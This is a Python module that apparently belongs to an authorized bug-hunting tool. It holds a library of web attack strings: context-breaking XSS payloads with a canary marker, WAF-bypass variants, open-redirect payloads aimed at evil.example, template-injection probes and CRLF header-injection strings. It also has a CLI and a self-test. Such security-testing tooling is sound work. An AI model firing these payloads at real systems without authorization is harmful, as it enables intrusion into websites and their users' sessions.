# engine/payloads.py
"""Deterministic payload library — the single source of attack strings.

Pure data + pure functions, stdlib only. The DOM-XSS harness
(`engine/verify/dom_xss_harness.py`) imports `xss_dom()` from here so the
vectors it fires and the vectors an operator can print are identical. Skills and
humans can list/export the library from the CLI.

Design notes:
- XSS is context-driven. A payload that works in an HTML text context dies in an
  attribute or JS-string context. `xss_dom()` returns a battery that breaks OUT
  of the common contexts (tag text, double/single-quoted attribute, <script>
  string, URL), so the harness proves execution regardless of where the
  reflection lands.
- Every DOM payload embeds a per-run CANARY (a unique marker) so an execution
  can never be confused with a coincidental page string. The harness supplies
  the marker; this module only shapes the vectors around it.
- WAF-bypass variants are transforms, not a dumping ground: case/encoding/
  comment tricks that commonly defeat naive filters, applied to a base vector.

Nothing here sends a request or touches the network. Payloads are inert until a
caller (the harness, under the scope gate) fires them at an authorized target.

CLI:
  python3 -m engine.payloads --list
  python3 -m engine.payloads --type xss
  python3 -m engine.payloads --type xss --waf
  python3 -m engine.payloads --type open-redirect
"""
from __future__ import annotations

import argparse
import sys

# --- XSS (context breakouts) ---------------------------------------------

def _xss_js(marker: str) -> str:
    """The JS a canary payload runs: hit the hooked sink AND a dialog, so the
    harness confirms execution whether or not dialogs are intercepted."""
    return "window.__bhx&&window.__bhx('%s');alert('%s')" % (marker, marker)


def xss_dom(marker: str):
    """A battery of execution payloads for one injection point, each carrying
    `marker`. Returns (vector_label, payload_string) pairs. Ordered cheap->rich
    so the harness can stop at the first CONFIRMED.

    Covers: HTML-text tag injection, double- and single-quoted attribute
    breakout, <script> string breakout, and the javascript: URI sink."""
    js = _xss_js(marker)
    return [
        ("img-onerror",      '"><img src=x onerror="%s">' % js),
        ("svg-onload",       '"><svg onload="%s">' % js),
        ("script-breakout",  "</script><script>%s</script>" % js),
        ("js-uri",           "javascript:%s" % js),
        ("attr-breakout-dq", '" autofocus onfocus="%s' % js),
        ("attr-breakout-sq", "' onmouseover='%s' x='" % js),
        ("body-onload",      '"><body onload="%s">' % js),
        ("details-ontoggle", '"><details open ontoggle="%s">' % js),
        ("iframe-srcdoc",    '"><iframe srcdoc="&lt;script&gt;%s&lt;/script&gt;">' % js),
    ]


# Static reference sets for CLI printing / skill reference. These are templates:
# a human substitutes a marker/collaborator domain. The harness does NOT use
# these — it uses xss_dom() with a live canary.
_XSS_REFERENCE = [
    "<script>alert(1)</script>",
    "\"><img src=x onerror=alert(1)>",
    "'><svg/onload=alert(1)>",
    "javascript:alert(1)",
    "'-alert(1)-'",
    "\";alert(1);//",
    "<iframe src=javascript:alert(1)>",
    "<details open ontoggle=alert(1)>",
    "{{constructor.constructor('alert(1)')()}}",   # CSTI (Angular-style)
    "${alert(1)}",                                  # template-literal CSTI
]

# WAF-bypass transforms applied to a base vector. Each is a (label, string).
_XSS_WAF = [
    ("mixed-case-tag",      "<ScRiPt>alert(1)</ScRiPt>"),
    ("no-space-slash",      "<svg/onload=alert(1)>"),
    ("html-entities",       "&lt;img src=x onerror=alert(1)&gt;"),
    ("null-byte-tag",       "<scri\x00pt>alert(1)</scri\x00pt>"),
    ("comment-break",       "<img src=x o/**/nerror=alert(1)>"),
    ("backtick-call",       "<img src=x onerror=alert`1`>"),
    ("throw-onerror",       "<img src=x onerror=throw/**/onerror=alert,1>"),
    ("unicode-escape",      "<img src=x onerror=\\u0061lert(1)>"),
    ("double-url-encode",   "%253Cscript%253Ealert(1)%253C%252Fscript%253E"),
    ("overlong-tag",        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>"),
]

# --- other high-value classes (reference templates for the CLI) -----------

_OPEN_REDIRECT = [
    "https://evil.example/",
    "//evil.example",
    "/\\evil.example",
    "https:/evil.example",
    "https://target.example.evil.example",
    "https://evil.example%2f%2e%2e",
    "\\/\\/evil.example",
    "javascript:alert(1)",          # redirect sink that feeds location = DOM XSS
]

_SSTI = [
    "{{7*7}}",            # Jinja2/Twig detection
    "${7*7}",             # JSP EL / template literal
    "#{7*7}",             # Ruby / Thymeleaf
    "<%= 7*7 %>",         # ERB
    "{{7*'7'}}",          # distinguish engines (Jinja -> 7777777)
    "${{7*7}}",           # nested
    "#{T(java.lang.Runtime)}",   # SpEL probe (detection only)
]

_CRLF = [
    "%0d%0aSet-Cookie:bhx=1",
    "%0d%0aX-Bhx:1",
    "%E5%98%8A%E5%98%8DX-Bhx:1",   # unicode-to-CRLF normalization
    "%0aX-Bhx:1",
    "%23%0d%0aX-Bhx:1",
]

_CATEGORIES = {
    "xss": (_XSS_REFERENCE, _XSS_WAF),
    "open-redirect": (_OPEN_REDIRECT, []),
    "ssti": (_SSTI, []),
    "crlf": (_CRLF, []),
}


def categories():
    return sorted(_CATEGORIES)


def get(category: str, waf: bool = False):
    """Return the reference payloads for a category. With waf=True, return the
    WAF-bypass variants (XSS only; empty list for classes without them)."""
    if category not in _CATEGORIES:
        raise KeyError(category)
    base, bypass = _CATEGORIES[category]
    return [p for _, p in bypass] if waf else list(base)


# --- CLI ------------------------------------------------------------------

def _main(argv=None):
    ap = argparse.ArgumentParser(description="bughunter payload library (inert; local only)")
    ap.add_argument("--list", action="store_true", help="list categories")
    ap.add_argument("--type", help="print payloads for a category")
    ap.add_argument("--waf", action="store_true", help="print WAF-bypass variants (xss)")
    args = ap.parse_args(argv)

    if args.list or not args.type:
        print("categories: " + ", ".join(categories()))
        return 0
    try:
        for p in get(args.type, waf=args.waf):
            print(p)
    except KeyError:
        print("unknown category: %s (try --list)" % args.type, file=sys.stderr)
        return 2
    return 0


def _selftest():
    # xss_dom: carries the marker, distinct vectors, nothing inert-only.
    m = "bhxCANARY01"
    battery = xss_dom(m)
    assert len(battery) >= 7, "too few DOM vectors"
    labels = [lbl for lbl, _ in battery]
    assert len(labels) == len(set(labels)), "duplicate vector labels"
    for lbl, raw in battery:
        assert m in raw, "payload %s dropped the canary" % lbl
        assert "window.__bhx" in raw and "alert(" in raw, lbl
    # two different markers never collide (uniqueness is what makes a hit real)
    assert xss_dom("AAA")[0][1] != xss_dom("BBB")[0][1]

    # categories + get()
    assert "xss" in categories()
    assert get("xss"), "empty xss reference set"
    assert get("xss", waf=True), "empty xss waf set"
    assert get("open-redirect") and get("open-redirect", waf=True) == []
    try:
        get("nope")
        raise AssertionError("unknown category should raise")
    except KeyError:
        pass

    # CLI paths don't explode
    assert _main(["--list"]) == 0
    assert _main(["--type", "xss"]) == 0
    assert _main(["--type", "xss", "--waf"]) == 0
    assert _main(["--type", "nope"]) == 2

    print("payloads.py self-test: PASS")


if __name__ == "__main__":
    # No args -> self-test (offline). Args -> CLI.
    if len(sys.argv) == 1:
        _selftest()
    else:
        raise SystemExit(_main())
